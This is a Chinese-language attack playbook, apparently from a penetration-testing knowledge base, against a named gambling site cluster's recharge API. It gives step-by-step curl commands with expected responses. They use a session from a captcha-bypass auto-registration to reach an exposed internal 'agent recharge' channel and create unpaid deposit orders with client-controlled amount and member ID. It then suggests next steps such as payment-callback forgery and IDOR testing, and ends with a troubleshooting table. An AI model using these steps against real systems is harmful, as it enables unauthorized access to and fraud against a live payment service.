# 122.vip 站群 /api/recharge/transfer：内部代客充值通道暴露 + 金额/用户标识客户端可控

## 适用面 / 前置条件
- 目标为 122.vip 站群（`781ksj.1220030.com`；Nuxt 前端 + Spring 多上游，`/api` 统一鉴权过滤器 + 前端设备头族）。
- **任意有效会员会话**（JWT）。可由同站极验4 双层绕过自动注册取得（见 kb#1200），也可用任意自助注册账号；不需要实名、不需要充值记录。
- 设备头族：`client-type` / `x-request-source` / `timestamp` / `sign` / `version` / `deviceVersion` / `device-id` / `lang` / `Xign`。用前端公开算法离线生成（`gen_headers.py --path <path>`），随路径与时间变化，勿抄死值。
- `curl --http1.1`；主站直连常超时，可用平台代理出口；串行 ≥1.3s。

## 步骤（4 步，全部只读 + 1 笔未支付订单）
### 0) 连通性 / 会话基线
```bash
H=https://781ksj.1220030.com
# 连通性（无鉴权白名单端点）
curl -sk --http1.1 "$H/api/config/system"      # 期望 200，约 3316B 业务 JSON
# 会话基线（Authorization 放 JWT 原值）
curl -sk --http1.1 -H "Authorization: $TK" "$H/api/user/info"
# 期望 200 / 1112B：{"code":0,...,"data":{"account":"<自建账号>","balance":0.0000,...}}
# 阴性对照：不带 Authorization → 200 / 86B {"code":401,...}
```

### 1) 余额基线（用于最后判「是否入金闭环」）
```bash
curl -sk --http1.1 -H "Authorization: $TK" "$H/api/game/queryAllPlatformBalance"
# 期望 200：{"code":0,"data":{"balance":0.00,"freeze":0.0000,"gameBalance":[...全部 0]}}
```

### 2) 充值渠道目录 + 渠道明细（关键：暴露内部「代客充值」通道）
```bash
curl -sk --http1.1 -H "Authorization: $TK" "$H/api/recharge/get_pay_types/v2"
# 期望 200：data.onlinePay / tranPay / virtualPay 三组（支付宝/微信/银行/USDT 聚合商等）

curl -sk --http1.1 -H "Authorization: $TK" \
  "$H/api/recharge/get_accounts_channels/v2?payType=bank&type=1"
# 期望 200 / 约 1424B，命中内部通道：
# data[0] = {"id":13,"mode":1,"account":"代客充值提交通道②","minAmountPerOrder":500,
#            "maxAmountPerOrder":500000,"rate":0,"validateCodeEnabled":0,"voucherSwitch":0}
# data[1] = {"id":60,"mode":1,"account":"代客充值提交通道③","minAmountPerOrder":100,
#            "maxAmountPerOrder":1000000,"rate":0,"voucherSwitch":0}
```
判据：`account`/`name`/`bankName` 三字段同名、无真实银行账户信息、`rate=0`、`voucherSwitch=0` ⇒ 内部代客通道，不是普通收款通道。
对照：`payType=P2PWallet` → `{"code":400,"message":"支付方式已关闭"}`；`payType=USDT` / `CBiPay` → `{"code":0,"data":[]}`（渠道差异，不要据此判死）。

### 3) 零支付建单（决定性）
```bash
curl -sk --http1.1 -X POST "$H/api/recharge/transfer" \
  -H "Authorization: $TK" \
  -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
  --data 'payAccountId=60&amount=100&rechargePerson=TestUser&accountType=0&memberId=0&remark=test&payType=bank'
# 期望 200 / 约 462B：
# {"code":0,"message":"操作成功","data":{
#   "payAccountOwner":"代客充值提交通道③","payAccountAccount":"代客充值提交通道③",
#   "amount":100,"orderNo":"R20261110141748328399477","orderExpireTime":30,
#   "createTime":1794291468000,"payTypeName":"银行转账","status":null}}
```

## 判据（三条同时成立）
1. `code=0` 且返回 `orderNo`（形态 `R<yyyyMMddHHmmss><随机>`）+ `orderExpireTime=30` ⇒ 真实充值订单已创建，非伪成功回显。
2. `data.amount` 与提交的 `amount` 逐字一致，且 `memberId=0` 未被服务端改写为本人 id ⇒ **金额与用户标识两块参数均由客户端控制**（伪造入金链的核心前置）。
3. 建单前后 `queryAllPlatformBalance` 余额恒 0.00、订单 `status=null` ⇒ 仅到「订单生成」，**未入金**。据实按 high 登记，不评 critical。

## 定级边界（必须诚实写清）
- 已证：内部代客通道对普通注册用户暴露 + 金额客户端可控 + 零支付生成真实订单。
- 未证：仅凭该订单能否入账。`voucherSwitch=0` 使「我已付款/上传凭证」入口不可用；后续需转向 `orderVoucher`、`revoke`、支付回调伪造或状态机任一环节。
- 未做：未提交真实支付、未上传凭证、未调 revoke/callback、未做订单归属 IDOR（需第二账号）、未改余额。

## 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| 200 / 86B `{"code":401}` | 没带会话或 Authorization 格式不对（本族放 JWT 原值即可，不要多余前缀） |
| 200 但 `{"code":400,"message":"支付方式已关闭"}` | 该 payType 关闭，换 `bank` / 其它在目录里的 payType |
| `{"code":0,"data":[]}` | 该 payType 无可用通道（USDT/CBiPay 常见），不是漏洞不存在 |
| `{"code":500,"message":"服务器繁忙...[xxxxEX]"}` | 参数契约不符（检查 form-urlencoded 字段名与 payAccountId 是否为真实渠道 id） |
| 直接 TLS EOF / 000 | 走了本机代理或抖动，改 `--http1.1` 重试 / 换出口 |
| 金额被拒 | 该渠道有 `minAmountPerOrder`/`maxAmountPerOrder`；先读渠道明细再定 amount，不要断言「可突破下限」 |

## 复用要点
- 这类「代客充值 / 人工充值 / 补单通道」是内部运营通道，正常不应下发给会员端；`get_accounts_channels` 的 `data[]` 里凡见 `account` 与 `bankName` 同名、`rate=0`、无卡号，优先怀疑。
- 建单接口只要 `amount` 回显与提交一致、`memberId`/`userId` 不回填，就应登记为「金额/身份参数客户端可控」，它是后续回调伪造与状态机测试的入口，不等于入金成功。